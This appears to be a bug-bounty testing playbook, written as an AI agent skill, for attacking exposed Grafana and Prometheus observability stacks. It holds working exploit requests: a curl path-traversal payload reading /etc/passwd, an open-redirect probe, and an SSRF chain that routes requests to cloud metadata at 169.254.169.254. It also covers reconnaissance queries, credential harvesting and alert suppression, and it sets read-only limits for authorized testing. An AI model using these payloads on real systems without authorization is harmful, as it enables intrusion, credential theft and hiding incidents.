---
name: grafana_prometheus
description: "Grafana, Prometheus, Alertmanager and exporter security testing — turning exposed observability into SSRF, credential theft, RCE, and lateral movement into the internal network"
---

# Grafana & Prometheus (Observability Stack)

Observability stacks (Grafana + Prometheus + Alertmanager + Loki/Tempo/Jaeger + exporters) are among the highest-value pivots on a network. They are often exposed, run with weak or no auth, hold plaintext credentials for every backend they touch, and sit in a network position that reaches internal services and cloud metadata. Treat a reachable observability endpoint not as the finding but as the **entry point**: the goal is to pivot from "monitoring is exposed" into data-source credential theft, SSRF into the internal network, cloud key compromise, RCE, and cluster/host takeover.

## Attack Surface

**Grafana** (default `:3000`)
- Web UI + REST API (`/api/*`), login, org/user management, snapshots
- Data sources: stored connection details + credentials for Prometheus, Loki, Tempo, MySQL/Postgres, Elasticsearch, InfluxDB, CloudWatch, Azure Monitor, etc.
- Data source **proxy** (`/api/datasources/proxy/...`, `/api/ds/query`) — server-side HTTP client → SSRF primitive
- Plugins (incl. Image Renderer, Infinity) — extra SSRF/RCE surface
- Alerting → contact points/webhooks (outbound HTTP, another SSRF vector)

**Prometheus** (default `:9090`)
- Query API (`/api/v1/query`, `/graph`), config/target/status endpoints, federation, admin/lifecycle API

**Alertmanager** (default `:9093`)
- Alert/silence API (`/api/v2/*`), config with receiver credentials

**Exporters / adjacent** — node_exporter (`:9100`), cAdvisor/kubelet (`:4194`/`:10250`), kube-state-metrics (`:8080`), Pushgateway (`:9091`), Loki (`:3100`), Tempo, Jaeger UI (`:16686`), Thanos/Cortex/Mimir/VictoriaMetrics

## Reconnaissance

**Fingerprint & version** (version drives which CVEs apply)
```
GET /api/health                     # Grafana: {"version":"...","commit":"..."}
GET /api/frontend/settings          # buildInfo, enabled auth, datasource types
GET /login                          # Grafana login page / footer version
GET /api/v1/status/buildinfo        # Prometheus version
GET /metrics                        # any exporter → prometheus/node/go_* series
```

**Auth posture — always test unauthenticated first**
```
GET /api/datasources                # Grafana: 200 = anon/viewer has admin-ish read
GET /?orgId=1                        # anonymous access enabled? lands on dashboards
GET /api/v1/targets                  # Prometheus: 200 = no auth
GET /api/v2/status                   # Alertmanager: 200 = no auth
```

**Credential entry points**
- Grafana default creds `admin:admin` (the first-login change prompt has a **Skip** button). One attempt only; if it works, log in, screenshot the home page, log out — no changes
- Anonymous org access (`auth.anonymous`), open sign-up, guest/viewer roles
- Leaked Grafana API keys / service account tokens (`Authorization: Bearer glsa_...` / `eyJ...`) in JS bundles, git, CI logs

## Key Vulnerabilities & CVEs

### CVE-2021-43798 — Grafana pre-auth path traversal (arbitrary file read)
Grafana 8.0.0-beta1 → 8.3.0 (fixed 8.0.7, 8.1.8, 8.2.7, 8.3.1). Directory traversal through the plugin static route reads any file the process can, **no auth required**. Every install ships pre-installed plugins, so the path always exists.
```
curl --path-as-is 'http://host:3000/public/plugins/mysql/../../../../../../../../etc/passwd'
# other plugin ids that always exist: prometheus, graph, text, alertlist, table-old
```
What the bug exposes (describe it, do not fetch it): `grafana.ini` secrets, `grafana.db` (stored data-source credentials, sessions), environment and cloud credential files. Proof limits are below.

### CVE-2024-9264 — Grafana SQL Expressions RCE + LFI (DuckDB)
Grafana **11.0.x-11.2.x** before the October 2024 security releases (10.x not affected). The experimental SQL Expressions feature passes user input to the `duckdb` CLI insufficiently sanitized → command injection + arbitrary file read. Enabled by default for the API (feature-flag bug); exploitable **only if the `duckdb` binary is in Grafana's `$PATH`** (not shipped by default). Any user with **Viewer or higher** can exploit. CVSS 9.4.
- Probe: `POST /api/ds/query` with a `__expr__` query of type `sql` (`SELECT 1`); a "duckdb not found" error means not exploitable. Proof is one `read_csv_auto('/etc/hostname')`.

### CVE-2025-4123 — Grafana open redirect + stored XSS → SSRF chain
Encoded traversal in a client path redirects the victim to an attacker origin that can serve a malicious plugin → JavaScript in the Grafana origin. Fixed 10.4.18, 11.2.9, 11.3.6, 11.4.4, 11.5.4, 11.6.1 and 12.0.0 security releases. Harmless probe, look for a `Location` off-site:
```
GET /public/..%2F%5cexample.com%2F%3f%2F..%2F..
```
With the **Image Renderer** plugin the same flaw reaches full-read SSRF through `/render/public/...`; needs no login when anonymous access is on.

### CVE-2021-39226 / CVE-2024-1313 — Grafana snapshot auth bypass
Unauthenticated view of the lowest-key snapshot by requesting `/api/snapshots/:key` or `/dashboard/snapshot/:key` with the literal text `:key` (fixed 7.5.11 / 8.1.6). One view is the proof; never call the delete routes (CVE-2024-1313 is a cross-org delete).

### Prometheus / Alertmanager — exposure is the vuln (no auth by default)
Prometheus and Alertmanager ship with **no authentication**; the docs explicitly say do not expose them. There is rarely a CVE — reachability itself is the finding, and the payoff is recon + credential leakage + pivoting (below).

## Plugin and MCP Boundaries

Resolve installed Grafana, plugin, and MCP server builds separately; check current upstream advisories and vendor backports before applying a listed attack path or recommending a release.

- Plugin archives are extracted before signature verification. Test chained symlinks and containment before trusting a signature failure to prevent filesystem writes; archive installation is the required trigger ([extraction advisory](https://grafana.com/security/security-advisories/cve-2026-15815/)).
- Inventory mcp-grafana separately from Grafana. Trace `grafana_api_request` and `X-Grafana-URL` into destination selection; preventing token forwarding alone does not prevent SSRF ([MCP advisory](https://grafana.com/security/security-advisories/cve-2026-19516/)).

## Pivoting: Observability → Deeper Compromise

This is the core value. Chain each exposure into something that matters. Always articulate the pivot in the finding, not just the exposed endpoint.

**Bug-bounty limits for every pivot below** (`post_exploitation`):
read-only requests; metadata → role **name** only, never the credential path's
contents; data source creation, contact-point edits, silences and plugin
installs are writes — describe them, do them only with explicit program
permission, and delete anything you created. Never decrypt `grafana.db`
secrets, reuse harvested credentials, or post silences (that hides real
incidents from the program's on-call). File-read proof is `/etc/hostname`
plus the **names** of secret keys in `grafana.ini`, masked.

### 1. Grafana data-source proxy → full-read SSRF (internal net + cloud metadata)
Grafana OSS ships a **no-op URL validator** and an **empty `data_source_proxy_whitelist`** (empty = allow all). The proxy resolves the proxied path against the **selected data source's configured base URL**, so to reach an arbitrary host you must first create (or edit) a data source whose URL is the internal/metadata target — this needs data-source write permission (Editor/Admin, or any role granted `datasources:create`/`:write`). Reusing an ordinary Prometheus data-source id and appending a metadata path just hits Prometheus, not the metadata service — do not report that as SSRF. Once a data source points at the target, the proxy issues the request server-side and returns the **full response body**.
```
# Step 1: create/edit a data source with an attacker-chosen base URL, e.g.
POST /api/datasources  {"name":"x","type":"prometheus","access":"proxy",
                        "url":"http://169.254.169.254"}       # returns the new <id>
# Step 2: relay through THAT data source's id (path appended to its base URL):
GET /api/datasources/proxy/uid/<uid>/latest/meta-data/iam/security-credentials/    # AWS IMDSv1, role name only
# (older versions: /api/datasources/proxy/<id>/...)
# GCP: base url http://metadata.google.internal + header Metadata-Flavor: Google
#      → /computeMetadata/v1/instance/service-accounts/default/email
# Internal APIs, k8s API server, admin panels, other cloud services (one DS per host)
```
Reach to report: cloud role exposure; internal API reads; network mapping → next target. Also test the **alerting contact-point/webhook** (attacker-controlled outbound URL) and plugin SSRFs (e.g. Infinity CVE-2025-8341) as independent vectors. The **Image Renderer** is an SSRF vector too, but not via an arbitrary-URL proxy: it renders Grafana dashboard/panel render routes (`/render/d-solo/...`), so the SSRF arises when a render request is coerced to fetch an internal URL (e.g. chained with CVE-2025-4123), not from a `?url=` parameter.

### 2. Grafana admin → harvest every backend credential
Once authenticated (default creds, anon-admin, leaked token, or after CVE-2021-43798):
```
GET /api/datasources          # host, port, db, user for 5–15 backends
GET /api/admin/settings        # SMTP, LDAP bind, OAuth secrets, DB DSN (grafana.ini runtime)
```
Grafana stores backend passwords/tokens encrypted (`secureJsonData`) and the API does not echo them. The access itself is the impact: the admin can query each backend through Grafana. Show the data source list (type and name), not backend data.

### 3. Prometheus config/targets → leaked scrape credentials + inventory
```
GET /api/v1/status/config      # loaded prometheus.yml
GET /api/v1/targets            # every scrape target + discovery metadata labels
```
Prometheus renders secret-typed fields (`basic_auth.password`, `authorization.credentials`, bearer tokens, OAuth client secrets — including inside `remote_write`/`remote_read`) as `<secret>` in the config response, so do **not** report those as leaked unless the actual value is shown. What genuinely leaks: **usernames** (`basic_auth.username`), and — critically — **credentials embedded in target/endpoint URLs** (`https://user:pass@host/...`), which are *not* masked. `remote_write`/`remote_read` blocks still reveal internal backend endpoints (Grafana Cloud/Cortex/Mimir/Thanos hosts) and usernames even with secrets redacted. `kubernetes_sd_configs` and cloud SD expose internal DNS and can surface creds via URL fields. Target lists + `__meta_*`/`__address__` labels = a free internal network map (hostnames, ports, k8s namespaces, cloud instance IDs).

### 4. PromQL / metrics → internal topology, versions → known-CVE targeting
Metrics are a recon goldmine. Query without auth:
```
GET /api/v1/query?query=up                          # every monitored service (host:port)
GET /api/v1/query?query=node_uname_info             # kernel/OS/host
GET /api/v1/query?query=node_dmi_info               # cloud provider / hardware
GET /api/v1/query?query=node_network_info           # interfaces, internal IPs/MACs
GET /api/v1/query?query=kube_pod_info               # pods, namespaces, node IPs (KSM)
GET /api/v1/query?query=kube_node_info              # node hostnames, kubelet/kubeproxy versions
GET /api/v1/query?query={__name__=~"..._build_info"} # exact component versions
GET /api/v1/label/__name__/values                   # enumerate all metric names → app inventory
GET /federate?match[]=up                             # federation open (curl -g); one narrow selector is enough
```
Pivot: exact versions (`*_build_info`, `kube_node_info`) → map to CVEs and attack the vulnerable components; `up`/`kube_pod_info` → target list of internal services normally invisible from outside. cAdvisor/kubelet and kube-state-metrics reveal container images, args, labels (sometimes secrets in env-derived labels), and full cluster layout.

### 5. Alertmanager → credential theft, SSRF, and alert suppression (anti-forensics)
```
GET /api/v2/status             # config (receiver creds often masked, structure/routes leak)
GET  /api/v2/silences          # readable = writable in default deploys; NEVER POST a silence on a bug-bounty target
```
- Receiver config (`alertmanager.yml`) holds Slack webhook URLs, PagerDuty routing keys and SMTP passwords. If any show unmasked, report them redacted; do not send anything to them.
- Webhook receivers = SSRF: if you can influence the receiver URL, point it at internal endpoints.
- Silence abuse: an unauthenticated `POST /api/v2/silences` would suppress security/ops alerting — describe it as a **detection-evasion** impact from the open API; do not create one.

### 6. Logs/traces backends (Loki, Tempo, Jaeger) → secrets in transit
Exposed Loki (`/loki/api/v1/labels`, `/loki/api/v1/query_range`), Tempo and Jaeger UI (`:16686`) often hold headers, tokens, session cookies and SQL from real traffic. Show the label/service list and one narrow query with a small `limit` that proves a secret field exists, redacted; never use a captured token.

## Testing Methodology

1. **Discover** stack ports/services (`:3000/:9090/:9093/:9100/:3100/:16686`, `/metrics`, `/api/health`).
2. **Fingerprint versions** → shortlist applicable CVEs (43798, 9264, 4123, 39226/1313, Infinity 8341).
3. **Auth matrix** — unauth vs anon vs viewer vs default creds vs leaked token, per component.
4. **Recon-pivot** — pull Prometheus config/targets + PromQL inventory; enumerate Grafana `/api/datasources`.
5. **SSRF-pivot** — data source proxy / render / webhook → internal services + `169.254.169.254`.
6. **Credential exposure** — which secrets are readable (names, masked); do not reuse them.
7. **Stop** — once the reach is shown within the limits above.

## Validation

- SSRF: show a response body from an internal-only URL returned through Grafana (role name, service banner), not just timing.
- Credential exposure: the field name and a masked value; explain what it opens without using it.
- File read (43798): `/etc/hostname` with `--path-as-is`; note the affected version.
- RCE (9264): confirm `duckdb` in PATH first; demonstrate command execution or file read; note version 11.x.
- Recon: for Prometheus/Alertmanager exposure, pair the open endpoint with the concrete sensitive data recovered (leaked creds, internal inventory) so the finding shows impact, not just "it's reachable".

## False Positives / Down-rate

- Endpoint reachable only from localhost / same trusted segment by design, behind an authenticating reverse proxy (test through the real ingress).
- Grafana Enterprise (real URL validator) or OSS with a configured `data_source_proxy_whitelist` → SSRF blocked.
- CVE-2024-9264 with **no `duckdb` in PATH** → not exploitable (do not report as RCE).
- Patched versions (Grafana ≥ the fixed release for each CVE; check `/api/health`).
- **Demo/sandbox instances with synthetic data** — down-rate per demo-data guidance; exposed monitoring of a throwaway target is low impact.
- Metrics that are genuinely public/non-sensitive (e.g. an intentionally public status page).

## Pro Tips

1. Always fingerprint the version first (`/api/health`, `/api/v1/status/buildinfo`) — it decides RCE vs read vs recon.
2. The exposed dashboard is never the finding; the pivot is. Chain to metadata creds, backend creds, or RCE before reporting.
3. Prometheus `<secret>` masking is incomplete — hunt usernames and **URL-embedded creds** in `/api/v1/status/config` and `remote_write`.
4. Grafana queries its own backends through the data source proxy, so admin access already means backend access.
5. `*_build_info` and `kube_node_info` metrics hand you exact component versions — turn them straight into CVE targets.
6. Pair with `ssrf`, `information_disclosure`, `kubernetes`, `aws`/`gcp`, and `authentication_jwt` skills; use `nuclei` templates (`grafana-*`, `prometheus-*`) for fast triage.
7. On k8s, an exposed Prometheus/KSM often reveals the whole cluster topology and image versions with zero auth — prioritize it as a recon multiplier.

## Real-world patterns

`search_reports(query="grafana <issue>")`:

- Snapchat #663628 — access to multiple production Grafana dashboards ($10,000).
- GitLab #498964 — full access to internal dashboards/Prometheus instances; #878779 — full-read SSRF via internal Grafana.
- Aiven #1415820 — Grafana 8.x path traversal (CVE-2021-43798) arbitrary file read ($1,000); #1200647 — Grafana RCE via SMTP parameter injection ($5,000).
- MariaDB #1419213 — Grafana LFI on a public instance.

## Triage reality

- Anonymous dashboards with internal metrics: medium/high depending on data; datasource proxy SSRF and file read: high; version-matched CVEs need reproduction (`version_1day`).
